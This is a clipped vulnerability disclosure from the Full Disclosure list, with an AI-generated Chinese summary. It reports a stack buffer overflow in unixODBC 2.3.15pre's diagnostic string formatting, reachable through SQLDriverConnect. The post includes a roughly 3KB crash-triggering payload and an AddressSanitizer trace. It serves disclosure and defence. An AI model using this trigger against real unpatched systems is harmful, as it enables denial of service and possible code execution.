---
title: unixODBC 2.3.15pre Stack-Based Buffer Overflow in unixODBC Diagnostic String Formatting
source: https://seclists.org/fulldisclosure/2026/Dec/37
source_host: seclists.org
clip_date: 2026-12-17T14:54:19+08:00
trace_id: 3494bb46-9ad2-4be1-85c9-b36c3bdb3e03
content_hash: b4f70d59b8792f7e116309c7c5f53a42aab39e63d448887da9eaf808568838d4
status: synced
tags:
  - 漏洞分析
  - 栈溢出
series: null
feed_source: Full Disclosure·漏洞披露
ai_summary: "**TL;DR：** unixODBC 2.3.15pre 的诊断信息格式化函数 `__string_with_length()` 用无界 `sprintf()` 拼接字符串，并且不校验目标缓冲区容量；传入约 3KB 载荷即可经 `SQLDriverConnect` 触发栈缓冲区溢出。"
ai_summary_style: key-points
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43975244-d011-816a-8025-fe33d465dbb0
ioc:
  cves: []
  cwes: []
  hashes:
    - bdc1d7ba27eca48615c2a0dd25de151c9cdd1ef0
    - f45955343fea83869ce0f3f3f68aca86cfe3ad6b
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> **TL;DR：** unixODBC 2.3.15pre 的诊断信息格式化函数 `__string_with_length()` 用无界 `sprintf()` 拼接字符串，并且不校验目标缓冲区容量；传入约 3KB 载荷即可经 `SQLDriverConnect` 触发栈缓冲区溢出。
> 
> - **漏洞位置：** `DriverManager/__info.c` 中的 `__string_with_length()` 用 `sprintf()` 构造诊断消息，仅依赖格式化精度而非显式的边界检查；格式化发生在密码掩码之前。
> - **调用链：** `__string_with_length_hide_pwd()`（`__info.c:3355`）调用该函数创建诊断字符串，而上层入口是 `SQLDriverConnect`（`SQLDriverConnect.c:748`）。
> - **验证结果：** 实际测试中，以长度约 3016 字节的 `const SQLCHAR payload[]` 作为输入（内容为全 `'A'`），ASan 报告 `stack-buffer-overflow`，写大小为 3016，调用堆栈为 `vsprintf` → `sprintf` → `__string_with_length`，平台为 aarch64 Linux。
> - **根因：** 字符长度参数校验不当，且使用了无界格式化操作。
> - **安全影响：** 会导致栈内存破坏、程序异常终止、拒绝服务、进程完整性受损，最严重时可任意代码执行。

## Full Disclosure mailing list archives

## unixODBC 2.3.15pre Stack-Based Buffer Overflow in unixODBC Diagnostic String Formatting

* * *

*From*: Ron E <ronaldjedgerson () gmail com>  
*Date*: Tue, 15 Dec 2026 16:30:34 -0500  

* * *

```python
*Description*

The information system contains a stack-based buffer overflow vulnerability
within the unixODBC diagnostic tracing implementation due to improper
length validation and insufficient destination-buffer bounds checking.

The *__string_with_length()* function uses an unbounded string-formatting
operation when constructing diagnostic messages. The implementation does
not consistently enforce the destination buffer's capacity.
*Vulnerable Code Snippet*

*File:* DriverManager/__info.c

The affected function uses sprintf() to construct diagnostic messages. The
formatting operation does not explicitly enforce the destination buffer's
capacity. The formatting operation occurs before password masking. The
system relies on formatting precision rather than explicitly enforcing the
available destination capacity.

The associated password-masking function invokes the affected formatter:


char * __string_with_length_hide_pwd(
    SQLCHAR *out, SQLCHAR *str, SQLINTEGER len )
{
    char *p = __string_with_length( out, str, len );
    /* password masking follows */



*Technical Evidence*const SQLCHAR payload[] =

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"

"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";


ERROR: AddressSanitizer: stack-buffer-overflow on address 0xffff9ee11590 at
pc 0xaaaae3219de4 bp 0xfffff8c451a0 sp 0xfffff8c44910
WRITE of size 3016 at 0xffff9ee11590 thread T0
    #0 0xaaaae3219de0 in vsprintf (/tmp/loglen_probe+0x59de0) (BuildId:
f45955343fea83869ce0f3f3f68aca86cfe3ad6b)
    #1 0xaaaae321b230 in sprintf (/tmp/loglen_probe+0x5b230) (BuildId:
f45955343fea83869ce0f3f3f68aca86cfe3ad6b)
    #2 0xffffa0afad98 in __string_with_length
/src/unixODBC/DriverManager/__info.c
    #3 0xffffa0afbabc in __string_with_length_hide_pwd
/src/unixODBC/DriverManager/__info.c:3355:15
    #4 0xffffa0a267c4 in SQLDriverConnect
/src/unixODBC/DriverManager/SQLDriverConnect.c:748:17
    #5 0xaaaae32d4348 in main /tmp/loglen_probe.c:17:11
    #6 0xffffa06f84c0  (/lib/aarch64-linux-gnu/libc.so.6+0x284c0) (BuildId:
bdc1d7ba27eca48615c2a0dd25de151c9cdd1ef0)
    #7 0xffffa06f8594 in __libc_start_main
(/lib/aarch64-linux-gnu/libc.so.6+0x28594) (BuildId:
bdc1d7ba27eca48615c2a0dd25de151c9cdd1ef0)
    #8 0xaaaae31f4dec in _start (/tmp/loglen_probe+0x34dec) (BuildId:
f45955343fea83869ce0f3f3f68aca86cfe3ad6b)
*Root Cause*

Improper validation of string-length parameters combined with the use of an
unbounded string-formatting operation.
*Security Impact*

   - Stack memory corruption.
   - Unexpected application termination.
   - Denial of service.
   - Compromise of process integrity.
   - Arbitrary code execution.

Ron Edgerson
Vulnerability Researcher & Exploit Developer

CVE Research | Binary Exploitation | Application & Systems Security
Responsible Disclosure • Proof-of-Concept Development

🌐 https://github.com/ob1sec
🔗 https://www.linkedin.com/in/ronedgerson1
<https://linkedin.com/in/yourhandle>
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
```
